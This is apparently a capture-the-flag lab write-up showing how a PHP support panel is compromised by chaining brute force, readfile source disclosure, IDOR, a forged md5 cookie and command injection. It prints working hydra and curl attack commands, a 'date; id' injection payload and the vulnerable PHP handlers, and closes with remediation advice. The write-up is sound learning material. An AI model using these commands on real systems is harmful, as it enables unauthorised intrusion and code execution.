# Support Operations Platform — Chaining Five Flaws to RCE

> **Category:** Web Application / Access Control · **Author:** Akash Patil
> **Chain:** Weak credentials → source disclosure (LFI) → IDOR → broken access control → command injection → **Remote Code Execution**

*Methodology write-up. Flags are redacted; the target was an authorised lab environment.*

---

## TL;DR

A "Support Operations Panel" exposed a login with no account lockout, a theme-loader that read arbitrary source files, an internal API with insecure object references, and an admin-only "diagnostics" feature that passed user input to a shell. Individually each issue looks minor. Chained together, they take an unauthenticated attacker from the login page to **remote code execution** as `www-data`.

| # | Vulnerability | Role in the chain |
|---|---------------|-------------------|
| 1 | Weak / brute-forceable credentials (no lockout) | Initial foothold (low-priv user) |
| 2 | Source disclosure via `readfile()` LFI | Leaked the admin password & app logic |
| 3 | IDOR / BOLA on the internal API | Enumerated the admin account |
| 4 | Broken access control (client-trusted cookie) | Unlocked the internal API |
| 5 | Command injection (prefix-only filter) | **RCE** on the host |

---

## 1. Reconnaissance

Directory enumeration revealed the application surface and — importantly — that directory indexing was enabled:

```
index.php      dashboard.php   api.php     config.php
footer.php     includes/       skins/      info.php  (exposed phpinfo)
```

An exposed `info.php` (phpinfo) leaked the full server configuration. Two settings mattered for later:

- `disable_functions` was **empty** → if code execution could be reached, `shell_exec()`/`system()` would work with no restriction.
- `display_errors` was **Off** → failed includes return a blank response, so "blank" had to be read as "path didn't resolve," not "no vulnerability."

Browsing `/skins/` (directory indexing) exposed a theme system: `default.php`, `red.php`, `green.php`, `blue.php`, selected by a `?skin=` parameter visible in the footer's theme switcher.

## 2. Foothold — Brute Force (No Lockout)

The login (`email` + `password`) was not SQL-injectable — an `OR`-based bypass and a time-based blind test both failed. However, the hinted support address plus the absence of rate-limiting/lockout made it brute-forceable:

```bash
hydra -l help@support.thm -P rockyou.txt <target> http-post-form \
  "/index.php:email=^USER^&password=^PASS^:Invalid credentials"
```

This recovered the helpdesk password and a low-privilege session. The dashboard confirmed a **"Helpdesk User"** role with no admin functionality.

## 3. Source Disclosure — `readfile()` LFI

The theme loader turned out to read files as **text** and echo them, confined to the web root:

```php
$requested = realpath('/var/www/html/skins/' . $_GET['skin'] . '.php');
if ($requested !== false && strpos($requested, realpath('/var/www/html')) === 0) {
    readfile($requested);   // reads as TEXT — leaks source, not executed
}
```

Because `readfile()` returns raw bytes (it does **not** execute PHP), traversal within the web root leaked application source:

```bash
curl -s -b cookie "http://<target>/dashboard.php?skin=../config"  # → config.php source
curl -s -b cookie "http://<target>/dashboard.php?skin=../api"     # → api.php source
```

`config.php` disclosed a master password value; `api.php` revealed an IDOR and a client-trusted access-control cookie (below).

> **Note:** this is *source disclosure only*, not RCE. A `readfile()`/`realpath()`-guarded LFI cannot execute code and cannot escape the web root — an `include()`-based LFI would be a different story.

**A lesson worth recording:** the leaked master password did not work verbatim at the login. It only succeeded after stripping a special character from it. A found secret that fails on the first literal attempt should be *mutated* (case, special characters, digits) and reused — not discarded.

## 4. Broken Access Control + IDOR — Enumerating the Admin

The internal API gated access on a **client-side cookie**:

```php
if (($_COOKIE['isITUser'] ?? md5('false')) !== md5('true')) { die('Access denied'); }
$id   = $_GET['id'] ?? $_SESSION['user_id'];
$user = $users[$id] ?? null;   // IDOR — object chosen by a user-supplied id
```

The cookie value is just `md5('true')` — trivially forged. With the cookie set, the `/user/<id>` endpoint (an IDOR) enumerated every account, revealing the administrator's email address and that the admin had no 2FA.

```bash
for i in 1 2 3; do
  curl -s -H "Cookie: PHPSESSID=<sid>; isITUser=$(printf true|md5sum|cut -d' ' -f1)" \
    "http://<target>/user/$i"
done
```

## 5. Privilege Escalation + RCE — Command Injection

Logging in as the administrator (using the mutated master password) set `$_SESSION['admin'] = true`, which unlocked an admin-only "system diagnostics" field. Its handler:

```php
if ($isAdmin && $_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['sys'])) {
    if (strpos($_POST['sys'], 'date') === 0) {   // only checks it STARTS WITH "date"
        $output = shell_exec($_POST['sys']);     // runs the WHOLE string
    }
}
```

The filter only verified that the input **starts with** `date`, while `shell_exec()` executed the entire string. Prefixing with `date` and chaining a second command bypassed it:

```bash
curl -s -b admincookie "http://<target>/dashboard.php" --data-urlencode "sys=date; id"
# → uid=33(www-data) ...  → RCE confirmed
```

With `disable_functions` empty, this gave full command execution as `www-data`, and from there access to the host and the engagement objectives.

## Remediation

| Issue | Fix |
|-------|-----|
| Brute-forceable login | Rate limiting, account lockout, MFA |
| Exposed phpinfo + directory indexing | Remove `info.php`; `Options -Indexes` |
| `readfile()` LFI / source disclosure | Allow-list skin values (`in_array($skin, [...])`); never pass user input to file functions |
| IDOR / BOLA | Enforce object-level authorization server-side; return only the caller's own records |
| Client-trusted `isITUser` cookie | Never derive authorization from a client value; use a server-side session role |
| Command injection | Don't shell out on user input; if unavoidable, `escapeshellarg()` + strict allow-list of the **whole** command, not a prefix |

## Key Takeaways

- **Chaining is the point.** No single finding here was "critical" alone; the impact came from stacking five of them.
- **`readfile()` LFI = disclosure, not RCE.** Knowing the exact sink (`readfile` vs `include`) tells you what's actually possible.
- **A prefix/fragment check is not sanitisation.** "Must start with X" is bypassed with `X; <command>`.
- **Don't trust client-side values for authorization**, and **don't discard a leaked secret after one literal try** — mutate it first.

---

*Written for learning and portfolio purposes. All testing was performed against an authorised lab target.*
